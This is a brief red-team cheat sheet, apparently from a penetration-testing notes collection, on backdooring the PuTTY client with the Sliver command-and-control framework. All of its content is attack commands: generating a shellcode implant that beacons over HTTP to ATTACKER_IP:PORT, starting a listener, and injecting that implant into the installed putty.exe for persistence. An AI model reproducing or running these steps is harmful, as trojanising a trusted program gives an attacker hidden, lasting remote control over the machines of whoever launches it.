# Backdoor

Example: PuTTY

### 1) Create a profile

```
sliver (BEACON) > profiles new --format shellcode --http ATTACKER_IP:PORT persistence-shellcode
```

Create listener

```
sliver (BEACON) > http -L ATTACKER_IP -l PORT
```

Upload Backdoor

```
sliver (BEACON) > backdoor --profile persistence-shellcode "C:\Program Files\PuTTY\putty.exe"
```

